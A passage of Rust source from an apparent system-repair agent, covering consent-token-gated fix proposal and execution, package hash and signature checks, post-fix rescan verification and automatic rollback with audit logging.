  id: serde_json::Value,
) -> JsonRpcResponse {
  if problem.problem_id.starts_with(RESERVED_CONSENT_KEY_PREFIX) {
    return JsonRpcResponse::error(
      id,
      INVALID_PARAMS,
      "problem_id must not start with the reserved '__' namespace prefix",
    );
  }

  let av_edr_required =
    crate::scanner::checks::persistence_audit::issue_requires_av_edr_escalation(&problem.issue());
  let escalation_value = if av_edr_required {
    serde_json::Value::String("av_edr_required".to_string())
  } else {
    serde_json::Value::Null
  };

  let mut plan = resolve_fix_plan(problem, ctx).await;
  if av_edr_required {
    let allowed = match &plan {
      FixPlan::Package { fix_package_id, .. } => is_av_edr_allowed_package(fix_package_id),
      FixPlan::NotActionable { .. } => true,
      FixPlan::Ai(_) | FixPlan::Minecraft { .. } => false,
    };
    if !allowed {
      plan = FixPlan::NotActionable {
        reason: AV_EDR_ESCALATION_REASON.to_string(),
      };
    }
  }
  let backup_recommendation = recommend_backup_for_plan_with_ctx(problem, &plan, ctx);
  let plan_digest = remember_fix_plan(&problem.problem_id, &plan, &backup_recommendation);

  let (proposal, source, fix_package_id) = match &plan {
    FixPlan::Package {
      fix_package_id,
      proposal,
      ..
    } => (proposal, "jfx_package", Some(fix_package_id.clone())),
    FixPlan::Ai(proposal) => (proposal, "ai", None),
    FixPlan::Minecraft { proposal, .. } => (proposal, "minecraft_native", None),
    FixPlan::NotActionable { reason } => {
      return JsonRpcResponse::success(
        id,
        serde_json::json!({
            "issue_id": problem.problem_id,
            "summary": reason,
            "steps": [],
            "risk_level": ai_fix::RiskLevel::Low,
            "requires_admin": false,
            "diagnosis": "",
            "confidence": 0.0,
            "consent_token": serde_json::Value::Null,
            "actionable": false,
            "no_fix_reason": reason,
            "source": "none",
            "fix_package_id": serde_json::Value::Null,
            "escalation": escalation_value,
            "backup_recommendation": backup_recommendation,
        }),
      );
    }
  };

  let consent_token = generate_consent_token();
  if let Err(e) = store_consent_token(
    propose_consent_key(&problem.problem_id),
    consent_token.clone(),
    Some(plan_digest),
  ) {
    return JsonRpcResponse::error(id, INTERNAL_ERROR, e);
  }
  info!(
      issue_id = %problem.problem_id,
      jfx_package = fix_package_id.as_deref().unwrap_or("none"),
      source,
      confidence = proposal.confidence,
      recommended_backup_scope = %backup_recommendation.recommended_scope,
      malware_risk = backup_recommendation.malware_risk,
      av_edr_required,
      "JFX fix proposed"
  );

  JsonRpcResponse::success(
    id,
    serde_json::json!({
        "issue_id": proposal.issue_id,
        "summary": proposal.summary,
        "steps": proposal.steps,
        "risk_level": proposal.risk_level,
        "requires_admin": proposal.requires_admin,
        "diagnosis": proposal.diagnosis,
        "confidence": proposal.confidence,
        "consent_token": consent_token,
        "actionable": true,
        "no_fix_reason": serde_json::Value::Null,
        "source": source,
        "source_detail": proposal.source,
        "fix_package_id": fix_package_id,
        "escalation": escalation_value,
        "backup_recommendation": backup_recommendation,
    }),
  )
}

/// Everything the production Fix It handlers need, resolved once per call.
struct ProductionFixDeps {
  router: std::sync::Arc<crate::routing::DiagnosticRouter>,
  cache: Option<crate::cache::PackageCache>,
  trusted_key_hex: Option<String>,
  rotation_keys: Vec<String>,
  base_dir: Option<PathBuf>,
  local_ai_llm: crate::routing::LocalAiLlmProvider,
}

impl ProductionFixDeps {
  fn resolve() -> Self {
    let base_dir = dirs::home_dir().map(|h| h.join(".justfixit"));
    let mut keys_iter = crate::cache::resolve_all_trusted_jfx_keys().into_iter();
    let trusted_key_hex = keys_iter.next();
    let rotation_keys: Vec<String> = keys_iter.collect();
    let cache = base_dir.as_deref().and_then(|dir| {
      match crate::cache::resolve_effective_catalog_base_dir(dir) {
        Ok(effective_dir) => crate::cache::PackageCache::open_active(&effective_dir).ok(),
        Err(e) => {
          warn!(error = %e, "invalid self-hosted catalog configuration; failing closed without cache");
          None
        }
      }
    });
    Self {
      router: shared_diagnostic_router(),
      cache,
      trusted_key_hex,
      rotation_keys,
      base_dir,
      local_ai_llm: crate::routing::LocalAiLlmProvider::new(),
    }
  }

  fn context(&self) -> FixContext<'_> {
    FixContext {
      router: &self.router,
      cache: self.cache.as_ref(),
      trusted_key_hex: self.trusted_key_hex.as_deref(),
      rotation_keys: &self.rotation_keys,
      base_dir: self.base_dir.as_deref(),
      dry_run: false,
      rescan: None,
      minecraft_instance: Some(&detect_minecraft_instance),
      ai_llm: Some(&self.local_ai_llm),
    }
  }
}

/// Propose a fix for a scanned problem (see [`propose_fix_dispatch`]).
async fn handle_propose_fix(
  params: Option<&serde_json::Value>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let Some(problem) = ProblemParams::from_params(params) else {
    return JsonRpcResponse::error(id, INVALID_PARAMS, "problem_id is required");
  };
  info!(problem_id = %problem.problem_id, category = %problem.category, "proposing fix");
  let deps = ProductionFixDeps::resolve();
  propose_fix_dispatch(&problem, &deps.context(), id).await
}

/// How a fix was confirmed.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Verification {
  Passed,
  Failed,
  Pending,
}

/// How post-fix verification behaves for a given problem and execution plan.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PostFixVerificationMode {
  /// Point-in-time repair: run immediate post-fix verification re-scan and
  /// auto-roll back if verification strictly confirms the issue persists.
  ImmediateRescan,
  /// Issue measured over a historical log, crash, or event window: pre-fix
  /// entries remain in history seconds after repair, so verification returns
  /// `Pending` and never triggers automatic rollback.
  HistoricalWindowPending,
  /// Repair initiates an asynchronous background rebuild/reindex (such as
  /// Spotlight re-indexing) that cannot settle within the 3-second re-scan
  /// window, so verification returns `Pending`.
  AsyncRebuildPending,
  /// Partner tool installer package: installs a helper utility for the user to
  /// run rather than immediately clearing the originating issue, so
  /// verification returns `Pending` and never triggers post-fix auto-rollback.
  ToolInstallPending,
}

impl PostFixVerificationMode {
  /// Classify post-fix verification behavior from an issue ID and loaded
  /// JFX-Diagnostic packages when no execution plan is inspected.
  pub fn for_issue(
    problem_id: &str,
    packages: &[crate::scanner::jfx_scanner::JfxDiagnosticPackage],
  ) -> Self {
    if problem_id == "macos-spotlight-stuck" {
      return Self::AsyncRebuildPending;
    }
    if problem_id == "macos-wifi-disconnects"
      || problem_id.starts_with("logerr-")
      // App-log scanner ids (`applog-<app>-fatal|errors`).
      || problem_id.starts_with("applog-")
      // Historical Windows Error Reporting (`wer-*`), macOS crash reports
      // (`crash-*`), Windows 7-day Event Log (`evtlog-*`), and Linux journalctl
      // (`journal-*`) windows still contain pre-fix entries seconds after repair.
      || problem_id.starts_with("wer-")
      || problem_id.starts_with("crash-")
      || problem_id.starts_with("evtlog-")
      || problem_id.starts_with("journal-")
      || crate::scanner::jfx_scanner::log_package_for_issue(problem_id, packages).is_some()
    {
      return Self::HistoricalWindowPending;
    }
    Self::ImmediateRescan
  }

  /// Classify post-fix verification behavior for `problem` and its resolved
  /// `plan` (checking partner tool installers, async rebuilds, historical
  /// windows, and point-in-time rescans).
  pub fn resolve(
    problem: &ProblemParams,
    plan: &FixPlan,
    packages: &[crate::scanner::jfx_scanner::JfxDiagnosticPackage],
    ctx: &FixContext<'_>,
  ) -> Self {
    if plan_is_partner_installer(plan, ctx) {
      return Self::ToolInstallPending;
    }
    if problem.problem_id == "macos-spotlight-stuck"
      || plan_package_id(plan) == Some("com.apple.spotlight.rebuild")
    {
      return Self::AsyncRebuildPending;
    }
    Self::for_issue(&problem.problem_id, packages)
  }

  /// Returns `true` when immediate post-fix verification is deferred
  /// (`Verification::Pending`) rather than re-scanned 3 seconds after fix.
  pub fn is_deferred(self) -> bool {
    !matches!(self, Self::ImmediateRescan)
  }
}

fn plan_package_id(plan: &FixPlan) -> Option<&str> {
  match plan {
    FixPlan::Package { fix_package_id, .. } => Some(fix_package_id.as_str()),
    FixPlan::Ai(proposal) => proposal
      .jfx_package
      .as_ref()
      .map(|loaded| loaded.package_id.as_str()),
    FixPlan::Minecraft { .. } | FixPlan::NotActionable { .. } => None,
  }
}

fn step_contains_opcode(step: &serde_json::Value, target: &str) -> bool {
  let Some(op_text) = step
    .get("op")
    .or_else(|| step.get("action"))
    .and_then(|v| v.as_str())
  else {
    return false;
  };
  if let Ok(parsed) = justfixit_jfx::parser::parse_operation(op_text) {
    return parsed.operation.operation_name() == target;
  }
  op_text
    .split_whitespace()
    .next()
    .is_some_and(|tok| tok.eq_ignore_ascii_case(target))
}

fn is_partner_installer_id(package_id: &str) -> bool {
  package_id.starts_with(PARTNER_PACKAGE_PREFIX)
    && (package_id.ends_with(".install") || package_id.ends_with(".install-ready"))
}

fn wire_package_is_installer(raw: &serde_json::Value) -> bool {
  let has_install = raw
    .pointer("/execution/steps")
    .and_then(|v| v.as_array())
    .is_some_and(|steps| {
      steps
        .iter()
        .any(|s| step_contains_opcode(s, "INSTALL_PACKAGE"))
    });
  let has_uninstall = raw
    .pointer("/rollback/steps")
    .and_then(|v| v.as_array())
    .is_some_and(|steps| {
      steps
        .iter()
        .any(|s| step_contains_opcode(s, "UNINSTALL_PACKAGE"))
    });
  if has_install && has_uninstall {
    return true;
  }
  raw
    .get("package_id")
    .and_then(|v| v.as_str())
    .is_some_and(is_partner_installer_id)
}

/// Returns `true` when `plan` is a partner tool installer package (ID matching
/// `com.justfixit.partner.*.install` / `.install-ready`, or Wire JFX 1.0
/// `execution.steps` containing `INSTALL_PACKAGE` paired with `rollback.steps`
/// containing `UNINSTALL_PACKAGE`).
///
/// Point-in-time partner service repairs (`*.service-repair`, `*.update-and-prep`)
/// without `INSTALL_PACKAGE` are excluded so immediate verification and
/// auto-rollback remain active for them. Partner tool installers are excluded
/// from post-fix auto-rollback while preserving mid-execution step failure
/// rollback inside `jfx_runner`.
pub fn is_partner_installer_package(plan: &FixPlan) -> bool {
  match plan {
    FixPlan::Package {
      fix_package_id,
      proposal,
      ..
    } => {
      if let Some(loaded) = proposal.jfx_package.as_ref() {
        wire_package_is_installer(&loaded.raw) || is_partner_installer_id(&loaded.package_id)
      } else {
        is_partner_installer_id(fix_package_id)
      }
    }
    FixPlan::Ai(proposal) => proposal.jfx_package.as_ref().is_some_and(|loaded| {
      wire_package_is_installer(&loaded.raw) || is_partner_installer_id(&loaded.package_id)
    }),
    FixPlan::Minecraft { .. } | FixPlan::NotActionable { .. } => false,
  }
}

fn plan_is_partner_installer(plan: &FixPlan, ctx: &FixContext<'_>) -> bool {
  if is_partner_installer_package(plan) {
    return true;
  }
  if let FixPlan::Package {
    fix_package_id,
    proposal,
    ..
  } = plan
    && proposal.jfx_package.is_none()
    && let Some(cache) = ctx.cache
  {
    let trusted_keys = ctx.effective_trusted_keys();
    if let Ok(crate::agent::fix_flow::VerifiedPackage::Wire(loaded)) =
      crate::agent::fix_flow::load_cached_verified_package_with_keys(
        cache,
        fix_package_id,
        &trusted_keys,
      )
    {
      return wire_package_is_installer(&loaded.raw) || is_partner_installer_id(&loaded.package_id);
    }
  }
  false
}

/// Verdict from a rescan: the fix failed only if the EXACT issue id is back.
pub fn verification_from_rescan(
  problem_id: &str,
  rescan_issue_ids: &[String],
) -> (Verification, &'static str) {
  if rescan_issue_ids.iter().any(|found| found == problem_id) {
    (Verification::Failed, STILL_DETECTED_NOTE)
  } else {
    (Verification::Passed, RESOLVED_NOTE)
  }
}

/// Verdict from a real rescan: "resolved" requires proof that the check that
/// raised the issue ran again. If that check is unknown or was not re-run,
/// the result is `Pending` ("could not verify"), never `Passed`.
pub fn verification_from_checked_rescan(
  problem_id: &str,
  origin_check: Option<&str>,
  rescan_checks_ran: &[String],
  rescan_issue_ids: &[String],
) -> (Verification, &'static str) {
  if rescan_issue_ids.iter().any(|found| found == problem_id) {
    return (Verification::Failed, STILL_DETECTED_NOTE);
  }
  match origin_check {
    Some(origin) if rescan_checks_ran.iter().any(|ran| ran == origin) => {
      (Verification::Passed, RESOLVED_NOTE)
    }
    _ => (Verification::Pending, NOT_RECHECKED_NOTE),
  }
}

/// Issue ids found and names of the checks that actually ran in `result`.
fn rescan_evidence(result: crate::scanner::ScanResult) -> (Vec<String>, Vec<String>) {
  let ran: Vec<String> = result
    .checks_run
    .into_iter()
    .filter(|c| c.status == "ran")
    .map(|c| c.name)
    .collect();
  (result.issues.into_iter().map(|i| i.id).collect(), ran)
}

async fn verify_fix(
  problem: &ProblemParams,
  plan: &FixPlan,
  ctx: &FixContext<'_>,
) -> (Verification, String) {
  let packages =
    crate::scanner::jfx_scanner::all_packages(&crate::scanner::jfx_scanner::diagnostics_dir());
  match PostFixVerificationMode::resolve(problem, plan, &packages, ctx) {
    PostFixVerificationMode::HistoricalWindowPending => {
      info!(
        problem_id = %problem.problem_id,
        mode = "historical_window_pending",
        "verification pending: historical-window issue is rechecked on the next scan"
      );
      return (Verification::Pending, PENDING_NOTE.to_string());
    }
    PostFixVerificationMode::AsyncRebuildPending => {
      info!(
        problem_id = %problem.problem_id,
        mode = "async_rebuild_pending",
        "verification pending: async background rebuild is rechecked on the next scan"
      );
      return (
        Verification::Pending,
        ASYNC_REBUILD_PENDING_NOTE.to_string(),
      );
    }
    PostFixVerificationMode::ToolInstallPending => {
      info!(
        problem_id = %problem.problem_id,
        mode = "tool_install_pending",
        "verification pending: partner tool installer is rechecked on the next scan"
      );
      return (Verification::Pending, TOOL_INSTALL_PENDING_NOTE.to_string());
    }
    PostFixVerificationMode::ImmediateRescan => {}
  }

  let Some(rescan) = ctx.rescan else {
    return verify_fix_with_scan_engine(problem).await;
  };
  let found = rescan(&problem.category);
  let (verdict, note) = verification_from_rescan(&problem.problem_id, &found);
  info!(problem_id = %problem.problem_id, verification = ?verdict, "post-fix verification");
  (verdict, note.to_string())
}

/// Re-scan with the real scan engine. The category scan is tried first; if it
/// did not re-run the check that raised the issue, every check is run.
async fn verify_fix_with_scan_engine(problem: &ProblemParams) -> (Verification, String) {
  let origin = crate::scanner::engine::issue_origin(&problem.problem_id);
  info!(problem_id = %problem.problem_id, category = %problem.category, origin_check = ?origin, "waiting 3s before verification re-scan");
  tokio::time::sleep(std::time::Duration::from_secs(3)).await;

  let mut scope = crate::scanner::ScanCategory::from_str(&problem.category);
  loop {
    let scan_scope = scope.clone();
    let rescan = tokio::task::spawn_blocking(move || ScanEngine::scan(Some(scan_scope))).await;
    let (found, ran) = match rescan {
      Ok(result) => rescan_evidence(result),
      Err(e) => {
        warn!(problem_id = %problem.problem_id, error = %e, "verification re-scan failed");
        return (Verification::Pending, NOT_RECHECKED_NOTE.to_string());
      }
    };
    let origin_reran = origin
      .as_deref()
      .is_some_and(|o| ran.iter().any(|name| name == o));
    let still_there = found.iter().any(|id| id == &problem.problem_id);
    if origin.is_some()
      && !origin_reran
      && !still_there
      && scope != crate::scanner::ScanCategory::All
    {
      info!(problem_id = %problem.problem_id, "category re-scan did not re-run the originating check; re-scanning all checks");
      scope = crate::scanner::ScanCategory::All;
      continue;
    }
    let (verdict, note) =
      verification_from_checked_rescan(&problem.problem_id, origin.as_deref(), &ran, &found);
    info!(problem_id = %problem.problem_id, verification = ?verdict, "post-fix verification");
    return (verdict, note.to_string());
  }
}

fn append_audit_record_in(base_dir: &std::path::Path, file_name: &str, record: &serde_json::Value) {
  let _ = ensure_private_dir(base_dir);
  let audit_dir = base_dir.join("audit");
  if ensure_private_dir(&audit_dir).is_err() {
    return;
  }
  if let Ok(mut f) = open_private_append(&audit_dir.join(file_name)) {
    use std::io::Write;
    let _ = writeln!(f, "{record}");
  }
}

fn append_audit_record_for_ctx(
  base_dir: Option<&std::path::Path>,
  file_name: &str,
  record: &serde_json::Value,
) {
  if let Some(dir) = base_dir {
    append_audit_record_in(dir, file_name, record);
  } else {
    append_audit_record(file_name, record);
  }
}

fn append_audit_record(file_name: &str, record: &serde_json::Value) {
  let Some(home) = dirs::home_dir() else {
    return;
  };
  append_audit_record_in(&home.join(".justfixit"), file_name, record);
}

/// What ran, in the shape both fix paths report.
struct FixRun {
  success: bool,
  steps_completed: usize,
  steps_total: usize,
  error: Option<String>,
  snapshot_name: Option<String>,
  changed_paths: Vec<String>,
  rolled_back: bool,
}

async fn run_fix_plan(
  plan: &FixPlan,
  consent_token: &str,
  backup_scope: crate::agent::snapshot::BackupScope,
  ctx: &FixContext<'_>,
) -> Result<FixRun, String> {
  match plan {
    FixPlan::NotActionable { reason } => Err(reason.clone()),
    FixPlan::Ai(proposal) => {
      let outcome = ai_fix::execute_approved_fix_with_scope(
        proposal,
        consent_token,
        ctx.base_dir,
        ctx.dry_run,
        backup_scope,
      )
      .await
      .map_err(|e| format!("fix execution failed: {e}"))?;
      Ok(FixRun {
        success: outcome.success,
        steps_completed: outcome.steps_completed,
        steps_total: outcome.steps_total,
        error: outcome.error,
        snapshot_name: outcome.snapshot_name,
        changed_paths: outcome.changed_paths,
        rolled_back: outcome.rolled_back,
      })
    }
    FixPlan::Minecraft { instance_path, .. } => {
      // Consent was validated by the caller; bind ExecutionGates to the verified
      // non-empty consent token alongside the kill switch.
      let gates = crate::agent::executor::ExecutionGates::new(
        ctx
          .base_dir
          .map(crate::safety::kill_switch::KillSwitch::new),
        crate::agent::executor::ConsentGate::token(
          consent_token.to_string(),
          consent_token.to_string(),
        ),
      )
      .with_backup_scope(backup_scope);
      gates.check().map_err(|e| e.to_string())?;
      let (report, system_ram) = diagnose_minecraft_instance(instance_path.clone()).await?;
      if report.issues.is_empty() {
        return Ok(FixRun {
          success: true,
          steps_completed: 0,
          steps_total: 0,
          error: None,
          snapshot_name: None,
          changed_paths: Vec::new(),
          rolled_back: false,
        });
      }
      let issues_found = report.issues.len();
      let run = run_minecraft_repair_with_scope(
        instance_path,
        &report,
        system_ram,
        issues_found,
        ctx.dry_run,
        false,
        backup_scope,
      )
      .await?;
      let failed = run.outcome.packages_failed;
      let error = if failed > 0 {
        Some(format!("{failed} repair step(s) failed"))
      } else if run.outcome.fixed_nothing() {
        Some("nothing was fixed: no missing dependency could be resolved".to_string())
      } else {
        None
      };
      Ok(FixRun {
        success: run.outcome.all_succeeded(),
        steps_completed: run.outcome.packages_succeeded,
        steps_total: run.outcome.packages_attempted,
        error,
        snapshot_name: run.undo_handle,
        changed_paths: run.outcome.changed_paths.clone(),
        rolled_back: run.rolled_back,
      })
    }
    FixPlan::Package {
      fix_package_id,
      package_sha256,
      ..
    } => {
      let cache = ctx.cache.ok_or("package cache is not available")?;
      if package_sha256.is_empty() {
        return Err("missing package SHA-256 consent binding; call propose_fix again".to_string());
      }
      {
        use sha2::{Digest, Sha256};
        let current_bytes = cache
          .load_by_id(fix_package_id, None)
          .map_err(|e| format!("cached package unavailable at execution time: {e}"))?;
        let current_sha256 = format!("{:x}", Sha256::digest(&current_bytes));
        if current_sha256 != *package_sha256 {
          return Err(
            "cached fix package changed since user consented; call propose_fix again".to_string(),
          );
        }
      }
      let trusted_keys = ctx.effective_trusted_keys();
      if trusted_keys.is_empty() {
        return Err("no trust anchor available for certified packages".to_string());
      }
      if !trusted_keys.iter().any(|k| decode_pubkey_hex(k).is_some()) {
        return Err("trusted public key is not a valid 32-byte hex key".to_string());
      }
      let mut gates = crate::agent::executor::ExecutionGates::new(
        ctx
          .base_dir
          .map(crate::safety::kill_switch::KillSwitch::new),
        crate::agent::executor::ConsentGate::token(
          consent_token.to_string(),
          consent_token.to_string(),
        ),
      )
      .with_backup_scope(backup_scope)
      .with_catalog_kill_switch_dir(cache.kill_switch_dir().to_path_buf());
      if let Some(dir) = ctx.base_dir {
        gates = gates
          .with_catalog_revocation_check(dir.to_path_buf())
          .with_undo_base_dir(dir.to_path_buf());
        if dir.file_name() == Some(std::ffi::OsStr::new(".justfixit"))
          && let Some(home) = dir.parent()
        {
          gates = gates.with_backup_home(home.to_path_buf());
        }
      }
      let outcome = crate::agent::fix_flow::execute_cached_package_with_keys(
        cache,
        fix_package_id,
        &trusted_keys,
        &gates,
        ctx.dry_run,
      )
      .await
      .map_err(|e| format!("fix execution failed: {e}"))?;
      Ok(FixRun {
        success: matches!(outcome.status, crate::ExecutionStatus::Success),
        steps_completed: outcome.steps_completed as usize,
        steps_total: outcome.steps_total as usize,
        error: outcome.error,
        snapshot_name: outcome.undo_handle,
        changed_paths: outcome.changed_paths,
        rolled_back: outcome.rolled_back,
      })
    }
  }
}

/// `approve_and_execute_fix` core, after the consent token was validated.
///
/// Executes the plan the user was shown by `propose_fix` (or resolves it now
/// for a caller that skipped propose) using the server-recommended backup scope.
/// A non-actionable problem is a JSON-RPC error ([`NOT_ACTIONABLE`]) and nothing
/// runs. The result carries `verification` ("passed" | "failed" | "pending"),
/// `verification_note`, and `backup_scope`.
pub async fn approve_and_execute_fix_dispatch(
  problem: &ProblemParams,
  consent_token: &str,
  ctx: &FixContext<'_>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  approve_and_execute_fix_dispatch_with_scope(problem, consent_token, None, ctx, id).await
}

/// Like [`approve_and_execute_fix_dispatch`], honoring an explicit caller
/// `backup_scope` override (or defaulting to the server-computed recommendation
/// when `None`).
pub async fn approve_and_execute_fix_dispatch_with_scope(
  problem: &ProblemParams,
  consent_token: &str,
  requested_backup_scope: Option<crate::agent::snapshot::BackupScope>,
  ctx: &FixContext<'_>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let remembered = PENDING_FIX_PLANS.lock().ok().and_then(|mut plans| {
    let now = Instant::now();
    plans.retain(|_, v| now.saturating_duration_since(v.issued_at) <= CONSENT_TOKEN_TTL);
    plans.remove(&problem.problem_id)
  });
  let (plan, backup_rec) = match remembered {
    Some(entry) => (entry.plan, entry.backup_recommendation),
    None => {
      let plan = resolve_fix_plan(problem, ctx).await;
      let rec = recommend_backup_for_plan_with_ctx(problem, &plan, ctx);
      (plan, rec)
    }
  };
  let effective_scope = requested_backup_scope.unwrap_or(backup_rec.recommended_scope);
  approve_and_execute_fix_with_plan(
    problem,
    plan,
    consent_token,
    effective_scope,
    backup_rec.malware_risk,
    ctx,
    id,
  )
  .await
}

/// Determine whether a Wire JFX 1.0 package permits automatic rollback when
/// post-fix verification confirms the originating issue still persists.
///
/// Uses canonical JFX 1.0 schema semantics:
/// - Denies automatic rollback when `rollback.steps` is missing or empty.
/// - Denies automatic rollback when every step in `execution.steps` sets
///   `on_fail` to `CONTINUE` or `LOG_WARNING` (case-insensitive), meaning no
///   execution step opted into abort/rollback semantics.
/// - Permits automatic rollback otherwise.
fn wire_package_permits_auto_rollback(raw: &serde_json::Value) -> bool {
  let rollback_has_steps = raw
    .pointer("/rollback/steps")
    .and_then(|v| v.as_array())
    .is_some_and(|steps| !steps.is_empty());
  if !rollback_has_steps {
    return false;
  }
  if let Some(exec_steps) = raw.pointer("/execution/steps").and_then(|v| v.as_array())
    && !exec_steps.is_empty()
  {
    let all_continue_only = exec_steps.iter().all(|step| {
      step
        .get("on_fail")
        .and_then(|v| v.as_str())
        .is_some_and(|policy| {
          matches!(
            policy.trim().to_ascii_uppercase().as_str(),
            "CONTINUE" | "LOG_WARNING"
          )
        })
    });
    if all_continue_only {
      return false;
    }
  }
  true
}

/// Determine whether `plan`'s rollback policy permits automatic post-fix
/// rollback when verification strictly confirms the issue still persists.
///
/// Partner tool installer packages are always excluded from post-fix
/// auto-rollback (mid-execution step failure rollback inside `jfx_runner`
/// remains controlled by `wire_package_permits_auto_rollback`).
fn package_permits_post_fix_auto_rollback(plan: &FixPlan, ctx: &FixContext<'_>) -> bool {
  if plan_is_partner_installer(plan, ctx) {
    return false;
  }
  match plan {
    FixPlan::Package {
      fix_package_id,
      proposal,
      ..
    } => {
      if let Some(loaded) = proposal.jfx_package.as_ref() {
        return wire_package_permits_auto_rollback(&loaded.raw);
      }
      if let Some(cache) = ctx.cache {
        let trusted_keys = ctx.effective_trusted_keys();
        if let Ok(verified) = crate::agent::fix_flow::load_cached_verified_package_with_keys(
          cache,
          fix_package_id,
          &trusted_keys,
        ) {
          return match verified {
            crate::agent::fix_flow::VerifiedPackage::Wire(loaded) => {
              !wire_package_is_installer(&loaded.raw)
                && wire_package_permits_auto_rollback(&loaded.raw)
            }
            crate::agent::fix_flow::VerifiedPackage::Legacy(pkg) => {
              !is_partner_installer_id(fix_package_id)
                && !matches!(pkg.on_fail, crate::FailurePolicy::Skip)
            }
          };
        }
      }
      true
    }
    FixPlan::Ai(proposal) => proposal
      .jfx_package
      .as_ref()
      .is_none_or(|loaded| wire_package_permits_auto_rollback(&loaded.raw)),
    FixPlan::Minecraft { .. } => true,
    FixPlan::NotActionable { .. } => false,
  }
}

/// Automatically roll back `run` when post-fix verification strictly confirms
/// the originating issue still persists (`Verification::Failed`), the run
/// succeeded without already rolling back, backup scope is not malware-safe,
/// the run is not a dry run, package rollback policy permits rollback, and a
/// rollback undo handle was captured.
///
/// Returns `Some(err)` if automatic rollback was attempted and failed (leaving
/// `run.rolled_back == false` and recording the failure cleanly in `run.error`).
#[allow(clippy::too_many_arguments)]
async fn maybe_auto_rollback_on_verification_failure(
  problem_id: &str,
  jfx_package: &str,
  plan: &FixPlan,
  backup_scope: crate::agent::snapshot::BackupScope,
  backup_malware_risk: bool,
  ctx: &FixContext<'_>,
  verification: Verification,
  verification_note: &mut String,
  run: &mut FixRun,
) -> Option<String> {
  let packages =
    crate::scanner::jfx_scanner::all_packages(&crate::scanner::jfx_scanner::diagnostics_dir());
  let probe_problem = ProblemParams {
    problem_id: problem_id.to_string(),
    title: String::new(),
    description: String::new(),
    category: String::new(),
    evidence: Vec::new(),
    fix_package_id: None,
  };
  if !run.success
    || verification != Verification::Failed
    || run.rolled_back
    || backup_malware_risk
    || backup_scope == crate::agent::snapshot::BackupScope::SkipMalwareSafe
    || ctx.dry_run
    || PostFixVerificationMode::resolve(&probe_problem, plan, &packages, ctx).is_deferred()
    || !package_permits_post_fix_auto_rollback(plan, ctx)
  {
    return None;
  }
  let snap = run.snapshot_name.as_deref()?.to_string();
  let resolved_base = ctx
    .base_dir
    .map(std::path::PathBuf::from)
    .or_else(|| dirs::home_dir().map(|h| h.join(".justfixit")));
  let Some(base_dir) = resolved_base else {
    let msg = "could not resolve agent base directory for automatic rollback".to_string();
    warn!(
      problem_id = %problem_id,
      jfx_package,
      snapshot_name = %snap,
      error = %msg,
      "automatic post-fix verification rollback failed"
    );
    run.rolled_back = false;
    let err_note = format!("auto-rollback failed: {msg}");
    run.error = Some(match run.error.take() {
      Some(existing) if !existing.is_empty() => format!("{existing}; {err_note}"),
      _ => err_note,
    });
    return Some(msg);
  };

  info!(
    problem_id = %problem_id,
    jfx_package,
    snapshot_name = %snap,
    "post-fix verification confirmed issue persisted; initiating automatic rollback"
  );
  match rollback_undo_handle(&base_dir, &snap, &run.changed_paths, false).await {
    Ok(rb_report) => {
      run.rolled_back = true;
      run.success = false;
      // Clear the consumed undo handle so callers/UI never present a stale Undo action.
      run.snapshot_name = None;
      if !verification_note.is_empty() && !verification_note.ends_with(' ') {
        verification_note.push(' ');
      }
      verification_note
        .push_str("Auto-rolled back after post-fix verification confirmed issue persisted.");
      if let Some(m) = crate::logging::metrics::global_metrics() {
        m.fix_rollbacks_total.add(1, &[]);
      }
      info!(
        problem_id = %problem_id,
        jfx_package,
        snapshot_name = %snap,
        method = %rb_report.method,
        registry_reverted = rb_report.registry_reverted,
        rollback_steps = rb_report.rollback_steps,
        "automatic post-fix verification rollback succeeded"
      );
      None
    }
    Err(rb_err) => {
      warn!(
        problem_id = %problem_id,
        jfx_package,
        snapshot_name = %snap,
        error = %rb_err.message,
        "automatic post-fix verification rollback failed"
      );
      run.rolled_back = false;
      let err_note = format!("auto-rollback failed: {}", rb_err.message);
      run.error = Some(match run.error.take() {
        Some(existing) if !existing.is_empty() => format!("{existing}; {err_note}"),
        _ => err_note,
      });
      Some(rb_err.message)
    }
  }
}

async fn report_ipc_outcome_with_reporter(
  reporter: &crate::agent::outcome_reporter::OutcomeReporter,
  status: &crate::ExecutionStatus,
  rolled_back: bool,
  duration_ms: u64,
  health_delta: f64,
  problem_sig: &str,
  fix_package_id: &str,
) -> bool {
  if !reporter.is_enabled() {
    return false;
  }
  let record = reporter.build_outcome_from_parts(
    status,
    rolled_back,
    duration_ms,
    health_delta,
    problem_sig,
    fix_package_id,
  );
  match reporter.report(record).await {
    Ok(()) => true,
    Err(e) => {
      warn!(error = %e, "IPC outcome telemetry report failed (non-fatal)");
      false
    }
  }
}

async fn approve_and_execute_fix_with_plan(
  problem: &ProblemParams,
  plan: FixPlan,
  consent_token: &str,
  backup_scope: crate::agent::snapshot::BackupScope,
  backup_malware_risk: bool,
  ctx: &FixContext<'_>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  approve_and_execute_fix_with_plan_and_reporter(
    problem,
    plan,
    consent_token,
    backup_scope,
    backup_malware_risk,
    ctx,
    None,
    id,
  )
  .await
}

#[allow(clippy::too_many_arguments)]
async fn approve_and_execute_fix_with_plan_and_reporter(
  problem: &ProblemParams,
  plan: FixPlan,
  consent_token: &str,
  backup_scope: crate::agent::snapshot::BackupScope,
  backup_malware_risk: bool,
  ctx: &FixContext<'_>,
  reporter_override: Option<&crate::agent::outcome_reporter::OutcomeReporter>,
  id: serde_json::Value,
) -> JsonRpcResponse {
  let started_at = Instant::now();
  let (plan_summary, _) = plan.audit_summary_and_risk();
  let (source, fix_package_id) = match &plan {
    FixPlan::Package { fix_package_id, .. } => ("jfx_package", Some(fix_package_id.clone())),
    FixPlan::Ai(_) => ("ai", None),
    FixPlan::Minecraft { .. } => ("minecraft_native", None),
    FixPlan::NotActionable { reason } => {
      info!(problem_id = %problem.problem_id, "approve refused: problem has no safe fix — nothing executed");
      return JsonRpcResponse::error(id, NOT_ACTIONABLE, reason.clone());
    }
  };
  let jfx_package = fix_package_id.as_deref().unwrap_or("none");
  info!(
    problem_id = %problem.problem_id,
    jfx_package,
    source,
    backup_scope = %backup_scope,
    backup_malware_risk,
    "fix execution started"
  );

